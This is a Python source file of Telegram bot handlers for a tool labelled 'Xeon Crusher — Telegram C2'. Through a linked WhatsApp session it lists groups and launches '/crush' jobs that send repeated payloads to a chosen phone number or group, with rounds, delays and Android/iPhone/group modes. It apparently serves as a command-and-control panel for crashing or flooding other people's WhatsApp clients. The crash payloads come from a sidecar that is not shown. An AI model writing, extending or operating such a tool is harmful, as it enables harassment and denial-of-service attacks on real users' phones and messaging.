"""All Telegram command handlers. Each maps to a sidecar RPC action."""
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ContextTypes
from telegram.constants import ParseMode

from bridge_client import rpc, stream_job
from config import ALLOWED_TG_IDS, KINDS, PAIRING_CODE
from state import STATE


def _guard(update: Update) -> bool:
    if not ALLOWED_TG_IDS:
        return True
    return update.effective_user.id in ALLOWED_TG_IDS


async def _deny(update: Update):
    await update.message.reply_text("unauthorized.")


# ─── /start ───────────────────────────────────────────────
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    await update.message.reply_text(
        "*Xeon Crusher — Telegram C2*\n\n"
        "/pair `<number>` — link WhatsApp (E.164, no +)\n"
        "/groups — list participating groups\n"
        "/crush `<target>` `<kind>` `<rounds>` `<delay_ms>` [payload]\n"
        "    kind = android | iphone | group\n"
        "/job `<job_id>` — live job progress\n"
        "/cancel `<job_id>` — stop a running job\n"
        "/status — sidecar health\n"
        "/logout — wipe WhatsApp session\n"
        "/features — show al1–al4 / il1–il4 / gl1–gl4 matrix",
        parse_mode=ParseMode.MARKDOWN,
    )


# ─── /pair ────────────────────────────────────────────────
async def cmd_pair(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    if not ctx.args:
        return await update.message.reply_text("usage: /pair 9199xxxxxxxx")
    number = ctx.args[0].lstrip("+").strip()
    r = await rpc("pair", {"number": number, "code": PAIRING_CODE})
    if not r.get("ok"):
        return await update.message.reply_text(f"pair failed: {r.get('err')}")
    STATE.set_pair(number, r.get("code", PAIRING_CODE))
    await update.message.reply_text(
        f"*pairing code:* `{r.get('code', PAIRING_CODE)}`\n"
        f"*number:* `{number}`\n\n"
        "WhatsApp → Linked Devices → Link with phone number → enter code.",
        parse_mode=ParseMode.MARKDOWN,
    )


# ─── /groups ──────────────────────────────────────────────
async def cmd_groups(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    r = await rpc("groups")
    if not r.get("ok"):
        return await update.message.reply_text(f"fail: {r.get('err')}")
    groups = r.get("groups", [])
    STATE.last_groups = groups
    if not groups:
        return await update.message.reply_text("no groups.")
    lines = [f"`{g['id']}` — {g['subject']} ({g['participants']})" for g in groups[:30]]
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.MARKDOWN)


# ─── /features ────────────────────────────────────────────
async def cmd_features(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    lines = []
    for kind, codes in KINDS.items():
        lines.append(f"*{kind}:* " + ", ".join(f"`{c}`" for c in codes))
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.MARKDOWN)


# ─── /crush ───────────────────────────────────────────────
async def cmd_crush(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    if len(ctx.args) < 4:
        return await update.message.reply_text(
            "usage: /crush <target> <kind> <rounds> <delay_ms> [payload]\n"
            "kind: android | iphone | group"
        )
    target = ctx.args[0]
    kind = ctx.args[1].lower()
    if kind not in KINDS:
        return await update.message.reply_text(f"bad kind. use one of: {', '.join(KINDS)}")
    try:
        rounds = int(ctx.args[2]); delay = int(ctx.args[3])
    except ValueError:
        return await update.message.reply_text("rounds and delay must be integers.")
    if rounds < 1 or rounds > 500:
        return await update.message.reply_text("rounds must be 1..500.")
    payload = " ".join(ctx.args[4:]) or "x"

    import uuid
    job_id = uuid.uuid4().hex[:8]
    STATE.new_job(job_id, target, kind, rounds, delay)

    msg = await update.message.reply_text(
        f"job `{job_id}` started\n"
        f"target: `{target}` | kind: `{kind}` | rounds: {rounds} | delay: {delay}ms",
        parse_mode=ParseMode.MARKDOWN,
    )

    async def on_event(ev):
        if ev.get("type") == "progress":
            STATE.update_job(job_id, ev.get("done", 0))
            if ev.get("done", 0) % max(1, rounds // 5) == 0 or ev.get("final"):
                await msg.edit_text(
                    f"job `{job_id}` — {ev.get('done', 0)}/{rounds}\n"
                    f"target: `{target}` | ok: {ev.get('ok', 0)} | fail: {ev.get('fail', 0)}",
                    parse_mode=ParseMode.MARKDOWN,
                )

    try:
        await stream_job("crush", {
            "jobId": job_id, "target": target, "kind": kind,
            "rounds": rounds, "delayMs": delay, "payload": payload,
        }, on_event)
    except Exception as e:
        await update.message.reply_text(f"job `{job_id}` error: {e}")


# ─── /job ─────────────────────────────────────────────────
async def cmd_job(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    if not ctx.args:
        return await update.message.reply_text("usage: /job <job_id>")
    job_id = ctx.args[0]
    j = STATE.jobs.get(job_id)
    if not j:
        return await update.message.reply_text("no such job.")
    await update.message.reply_text(
        f"job `{job_id}`: {j['done']}/{j['total']} — target `{j['target']}`",
        parse_mode=ParseMode.MARKDOWN,
    )


# ─── /cancel ──────────────────────────────────────────────
async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    if not ctx.args:
        return await update.message.reply_text("usage: /cancel <job_id>")
    job_id = ctx.args[0]
    r = await rpc("cancel", {"jobId": job_id})
    STATE.jobs.pop(job_id, None)
    await update.message.reply_text("cancelled." if r.get("ok") else f"fail: {r.get('err')}")


# ─── /status ──────────────────────────────────────────────
async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    r = await rpc("health")
    await update.message.reply_text(
        f"sidecar: {'up' if r.get('ok') else 'down'}\n"
        f"wa connected: {r.get('connected')}\n"
        f"paired: `{STATE.paired_number or '—'}`",
        parse_mode=ParseMode.MARKDOWN,
    )


# ─── /logout ──────────────────────────────────────────────
async def cmd_logout(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    r = await rpc("logout")
    STATE.connected = False
    STATE.paired_number = None
    await update.message.reply_text("logged out." if r.get("ok") else f"fail: {r.get('err')}")


# ─── inline group picker (bonus) ──────────────────────────
async def cmd_pick(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not _guard(update): return await _deny(update)
    if not STATE.last_groups:
        return await update.message.reply_text("run /groups first.")
    kb = [[InlineKeyboardButton(f"{g['subject']} ({g['participants']})", callback_data=f"grp:{g['id']}")]
          for g in STATE.last_groups[:15]]
    await update.message.reply_text("pick a group:", reply_markup=InlineKeyboardMarkup(kb))


async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if q.data.startswith("grp:"):
        gid = q.data.split(":", 1)[1]
        await q.edit_message_text(
            f"group selected: `{gid}`\n"
            f"now run: /crush {gid} group 50 3000",
            parse_mode=ParseMode.MARKDOWN,
        )
